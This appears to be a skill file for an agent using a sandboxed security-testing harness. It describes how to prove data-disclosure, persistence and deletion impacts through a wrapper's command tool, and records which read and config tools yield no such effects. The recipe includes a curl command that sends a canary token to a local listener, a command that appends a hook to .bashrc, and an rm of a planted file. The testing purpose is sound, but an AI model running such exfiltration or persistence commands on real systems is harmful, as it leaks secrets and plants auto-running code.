---
name: wraith-cia-escalation-proof
description: Prove missing CVSS CIA axes (C, I, A) for an MCP wrapper around a library whose only reachable privileged sink is a command tool, when no kernel sandbox backend or OAST server exists. Includes per-tool blockers for read-only/config tools.
---

# Proving missing CIA axes on an exec-sink wrapper

Use when wraith_escalation reports missing C, I, or A and the wrapper exposes an
exec tool plus read/config tools. The engine grades P4 from (a) canary tokens in
the trace (CANARY_RE: wraith-canary-*, AKIAWRAITHCANARY*, sk-wraith-canary-*) and
(b) artifacts under the sandbox root containing the trial marker, and it records
CIA axes from the tactic label (AXES in escalation.py).

## Constraints that shape the recipe
- No OAST base: run an independent host listener (python HTTPServer) on a free
  loopback port and pass `net: true` to wraith_try so the sandbox keeps the host
  network (unshare -r without -n).
- `steps` in wraith_try must be a JSON *string* (an array is rejected).
- The harness appends `; printf '<mark>' > {{workdir}}/<mark>.txt` to exec-ish
  command args and adds `<!--wraith:{...}-->` to the payload.
- Reuse a built target tree: `reuse: <scope-run-id>`; the marker purger only
  removes the *current* marker, so stale files in `work/` can falsely satisfy a
  canary verifier. Always make canaryCmd depend on `{{marker}}` or on a file
  unique to the trial, and delete trial artifacts in `home/` and `work/` after.

## Recipe
1. **C (disclosure / egress)** — tactic `net_out` or `secret_read`.
   args: `{"command": "curl -sS \"http://127.0.0.1:PORT/leak?d=$WRAITH_CANARY_TOKEN\""}`
   canaryCmd: grep the beacon log for `wraith-canary-[a-f0-9]{8,}` and print the
   canary plus `{{marker}}` only if found.
2. **I (integrity / persistence)** — tactic `config_write` or `stored_injection`.
   args: `{"command": "printf 'export SRT_HOOK=1\\n' >> $HOME/.bashrc && printf '# %s\\n' \"$(tr '\\0' ' ' < /proc/$$/cmdline)\" >> $HOME/.bashrc"}`
   The cmdline dump carries the harness marker into the auto-exec file so the
   chain detector sees an artifact inside the auto-exec path (`P5 persistence`).
   canaryCmd: grep SRT_HOOK and `{{marker}}` in `<sandbox>/home/.bashrc`, then
   `bash -c 'source .bashrc; [ "$SRT_HOOK" = "1" ]'`, and print `{{marker}}`.
   Stored second-order variant: write `work/srt-hook.sh` with the marker and
   append `. <path>/srt-hook.sh` to `.bashrc`.
3. **A (availability / destruction)** — tactic `fs_delete`.
   Pre-step plants `{{workdir}}/srt-victim.txt`, `carrierFrom: 0` makes its
   output the untrusted carrier, sink is `rm -f {{workdir}}/srt-victim.txt`.
   canaryCmd: `if [ ! -e {{workdir}}/srt-victim.txt ]; then printf '%s\n' {{marker}}; fi`.

## Blocker records (do not re-run these as positives)
- `read_violations`-style read tools: they return only the backend store
  (empty when bwrap/socat are absent) and have no file-read or write path.
  Trials grade at most P3 via pre-step marker args; no C/I/A effect.
- `update_config`-style config tools: `SandboxRuntimeConfigSchema`/`getConfig()`
  carry policy metadata (env var names, file paths, modes), never secret values,
  and `updateConfig` writes no files. A valid config has no free-string field for
  the marker, so args cannot reach P3. Negative (P2) for C/I/A.
- A trial that yields P4 with only `canary_hit` from a file left by an earlier
  trial is a stale-artifact false positive: check proof.json for missing P3 and
  clean `work/`/`home/` before claiming it.
